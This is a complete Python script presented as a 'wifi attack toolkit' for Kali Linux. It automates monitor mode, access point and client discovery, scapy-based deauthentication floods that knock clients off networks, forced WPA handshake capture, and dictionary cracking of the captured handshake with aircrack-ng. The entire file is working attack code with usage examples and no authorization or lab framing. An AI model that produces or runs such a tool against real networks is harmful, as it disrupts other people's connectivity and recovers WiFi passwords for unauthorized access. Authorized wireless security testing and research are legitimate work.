#!/usr/bin/env python3
"""
wifi.py — wifi attack toolkit for Kali
monitor mode / AP discovery / deauth / handshake capture / handshake crack
Requires: aircrack-ng suite (airodump-ng, aireplay-ng, airmon-ng, aircrack-ng)
          scapy for raw deauth: pip3 install scapy
Usage:
  python3 wifi.py scan wlan0                      # monitor-mode AP scan
  python3 wifi.py monitor wlan0                   # toggle monitor mode
  python3 wifi.py deauth wlan0mon AA:BB:CC:DD:EE:FF [--count 10]
  python3 wifi.py capture wlan0mon AA:BB:CC:DD:EE:FF --channel 6 --time 30
  python3 wifi.py crack capture.cap --wordlist /usr/share/wordlists/rockyou.txt
"""

import argparse
import os
import signal
import subprocess
import sys
import time

try:
    from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp, conf
    conf.verb = 0
    HAVE_SCAPY = True
except ImportError:
    HAVE_SCAPY = False


def run(cmd, check=True, capture=False):
    """Subprocess with loud failure."""
    r = subprocess.run(cmd, shell=False, check=check,
                       stdout=subprocess.PIPE if capture else None,
                       stderr=subprocess.PIPE if capture else None,
                       text=True if capture else None)
    return r.stdout if capture else None


def set_monitor(iface):
    """airmon-ng toggle: kill blockers, set mode. Returns monitor iface name."""
    print(f"[*] airmon-ng check kill (network managers pause) ...")
    run(["airmon-ng", "check", "kill"], check=False)
    run(["ip", "link", "set", iface, "down"])
    run(["iw", iface, "set", "monitor", "managed"])  # try managed->monitor
    run(["iw", "dev", iface, "set", "monitor", "monitor"], check=False)
    run(["ip", "link", "set", iface, "up"])
    r = run(["iw", "dev"], capture=True)
    print(r)
    mon = iface + "mon" if os.path.exists(f"/sys/class/net/{iface}mon") else iface
    print(f"[+] monitor iface: {mon}")
    return mon


def scan(mon, time_s=20, channel=None, csv_out="apscan"):
    """airodump-ng CSV scan. Parses aps and stations. Returns parsed dicts."""
    args = ["airodump-ng", mon, "-w", csv_out, "--write-interval", "1",
            "--output-format", "csv"]
    if channel:
        args += ["-c", str(channel)]
    proc = subprocess.Popen(args, stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)
    try:
        time.sleep(time_s)
    finally:
        proc.send_signal(signal.SIGINT)
        proc.wait()

    csv_file = csv_out + "-01.csv"
    if not os.path.exists(csv_file):
        print("[!] no csv produced — check interface and rfkill", file=sys.stderr)
        return {"aps": [], "clients": []}

    aps, clients = [], []
    section = 0
    with open(csv_file, errors="replace") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            if "Station MAC" in line:
                section = 1
                continue
            if section == 0 and len(line.split(",")) >= 14:
                p = [x.strip() for x in line.split(",")]
                if p[0] and p[0].lower() != "bssid":
                    aps.append({"bssid": p[0], "channel": p[3],
                                "privacy": p[5], "power": p[8],
                                "beacons": p[9], "essid": p[13]})
            elif section == 1 and len(line.split(",")) >= 6:
                p = [x.strip() for x in line.split(",")]
                if p[0] and p[0].lower() != "station mac":
                    clients.append({"station": p[0],
                                    "ap": p[5] if p[5] != "(not associated)" else None})
    os.remove(csv_file)
    return {"aps": aps, "clients": clients}


def deauth(mon, bssid, client=None, count=10, interval=0.2):
    """Raw deauth flood via scapy (unauthenticated frames, local RF only)."""
    if not HAVE_SCAPY:
        print("[!] scapy missing: pip3 install scapy", file=sys.stderr)
        return False
    dst = client if client else "ff:ff:ff:ff:ff:ff"
    pkt = RadioTap() / Dot11(addr1=dst, addr2=bssid, addr3=bssid) / \
        Dot11Deauth(reason=7)
    print(f"[*] deauth {count} -> dst={dst} bssid={bssid}")
    sendp(pkt, inter=interval, count=count, iface=mon, verbose=False)
    return True


def capture(mon, bssid, channel, time_s=60, client=None, out="handshake"):
    """Full capture loop: lock channel, airodump filter, deauth to force handshake."""
    args = ["airodump-ng", mon, "-c", str(channel),
            "--bssid", bssid, "-w", out]
    proc = subprocess.Popen(args, stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)
    time.sleep(3)
    cap = out + "-01.cap"
    print(f"[*] capturing {bssid} ch{channel}, deauth every 15s for {time_s}s")
    t0 = time.time()
    sent = 0
    while time.time() - t0 < time_s:
        # only deauth once a client is associated; broadcast nudge otherwise
        deauth(mon, bssid, client=client, count=5)
        sent += 5
        time.sleep(15)
    proc.send_signal(signal.SIGINT)
    proc.wait()
    # verify handshake presence
    r = subprocess.run(["aircrack-ng", cap], capture_output=True, text=True)
    got = "1 handshake" in r.stdout
    print(f"[{'+' if got else '!'}] handshake "
          f"{'CAPTURED' if got else 'not yet — rerun with more time/clients'}")
    print(f"    file: {cap}")
    return cap, got


def crack(cap, wordlist, bssid=None):
    """aircrack-ng dictionary run against the cap."""
    if not os.path.exists(cap):
        print(f"[!] no cap file: {cap}", file=sys.stderr)
        return None
    if not os.path.exists(wordlist):
        print(f"[!] no wordlist: {wordlist}", file=sys.stderr)
        return None
    args = ["aircrack-ng", "-w", wordlist, "-b", bssid, cap] if bssid else \
        ["aircrack-ng", "-w", wordlist, cap]
    r = subprocess.run(args, capture_output=True, text=True)
    for line in r.stdout.splitlines():
        if "KEY FOUND" in line:
            key = line.split("[", 1)[1].split("]")[0] if "[" in line else line
            print(f"[+] KEY FOUND: {key}")
            return key
    print("[-] not in this wordlist — bigger list or rules:")
    print("    aircrack-ng -w rockyou.txt --fork=4 capture.cap")
    print("    john --wordlist=rockyou.txt --rules handshake.hccapx")
    return None


def main():
    ap = argparse.ArgumentParser(description="wifi attack toolkit")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("monitor")
    p.add_argument("iface")

    p = sub.add_parser("scan")
    p.add_argument("iface")
    p.add_argument("--time", type=int, default=20)
    p.add_argument("--channel", type=int)

    p = sub.add_parser("deauth")
    p.add_argument("iface")
    p.add_argument("bssid")
    p.add_argument("--client", default=None)
    p.add_argument("--count", type=int, default=10)

    p = sub.add_parser("capture")
    p.add_argument("iface")
    p.add_argument("bssid")
    p.add_argument("--channel", type=int, required=True)
    p.add_argument("--time", type=int, default=60)
    p.add_argument("--client", default=None)
    p.add_argument("--out", default="handshake")

    p = sub.add_parser("crack")
    p.add_argument("cap")
    p.add_argument("--wordlist", required=True)
    p.add_argument("--bssid", default=None)

    args = ap.parse_args()

    if args.cmd == "monitor":
        set_monitor(args.iface)
    elif args.cmd == "scan":
        res = scan(args.iface, args.time, args.channel)
        print(f"{'BSSID':<18}{'CH':<4}{'ENC':<10}{'PWR':<5}ESSID")
        for a in res["aps"]:
            print(f"{a['bssid']:<18}{a['channel']:<4}{a['privacy']:<10}"
                  f"{a['power']:<5}{a['essid']}")
        print(f"\n[*] {len(res['clients'])} stations seen (targets for deauth)")
    elif args.cmd == "deauth":
        deauth(args.iface, args.bssid, args.client, args.count)
    elif args.cmd == "capture":
        capture(args.iface, args.bssid, args.channel, args.time,
                args.client, args.out)
    elif args.cmd == "crack":
        crack(args.cap, args.wordlist, args.bssid)


if __name__ == "__main__":
    main()
